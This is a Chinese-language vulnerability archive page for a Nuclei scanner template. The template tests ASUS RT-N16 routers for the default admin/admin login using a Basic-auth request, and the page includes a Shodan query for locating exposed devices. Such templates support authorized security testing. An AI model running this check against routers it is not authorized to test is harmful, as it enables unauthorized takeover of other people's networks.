---
title: 'asus-rtn16-default-login: ASUS RT-N16 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: asus
product: ASUS RT-N16
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/asus/asus-rtn16-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-UU09UbiGQQL3QYuDAeIHM2rsvenFLGortPEOWlViHROrwXZO2syreTNSjwk_dYwWyAcA6vU5HYLx7mtaV2u82fQUroOTw
references:
- https://router-network.com/asus/rt-n16
- https://www.asus.com/us/support/faq/1005263/
- https://modemly.com/login-to-Asus
- https://wiki.dd-wrt.com/wiki/index.php/Asus_RT-N16
- https://www.hardreset.info/devices/asus/asus-rt-n16/faq/default-login/default-login-asus/
- https://www.asus.com/us/support/faq/109928/
- https://www.routerdefaults.org/asus/rt-n16
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/asus/asus-rtn16-default-login.yaml
- https://dlcdnet.asus.com/pub/ASUS/wireless/RT-N16/NA7709_RT_N16_QSG.pdf
---

# asus-rtn16-default-login: ASUS RT-N16 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-UU09UbiGQQL3QYuDAeIHM2rsvenFLGortPEOWlViHROrwXZO2syreTNSjwk_dYwWyAcA6vU5HYLx7mtaV2u82fQUroOTw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ASUS RT-N16
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ASUS RT-N16 contains a default login vulnerability. Default admin login password 'admin' was found.

## PoC

```yaml
id: asus-rtn16-default-login

info:
  name: ASUS RT-N16 - Default Login
  author: ritikchaddha
  severity: high
  description: |
    ASUS RT-N16 contains a default login vulnerability. Default admin login password 'admin' was found.
  classification:
    cpe: cpe:2.3:h:asus:rt-n16:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: asus
    product: rt-n16
    shodan-query: "RT-N16"
  tags: default-login,asus,rt-n16,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      Authorization: "Basic {{base64(username + ':' + password)}}"

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'ASUS'
          - 'RT-N16'
          - 'System Status'
          - 'Network Map'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220759483c20aa388ab19b30fee9912b8d6dfd67c085fa61abe37c95221154cf486022100bbb3c6afa1d49c652ed053f940bfd2dac006c8dfc092588e988d90c815240b90:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_asus-rtn16-default-login-asus-rt-n16-default-login.yaml`](../../pocs/2025/2025_asus-rtn16-default-login-asus-rt-n16-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/asus/asus-rtn16-default-login.yaml
- https://router-network.com/asus/rt-n16
- https://www.asus.com/us/support/faq/1005263/
- https://modemly.com/login-to-Asus
- https://wiki.dd-wrt.com/wiki/index.php/Asus_RT-N16
- https://www.hardreset.info/devices/asus/asus-rt-n16/faq/default-login/default-login-asus/
- https://www.asus.com/us/support/faq/109928/
- https://www.routerdefaults.org/asus/rt-n16
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/asus/asus-rtn16-default-login.yaml
- https://dlcdnet.asus.com/pub/ASUS/wireless/RT-N16/NA7709_RT_N16_QSG.pdf
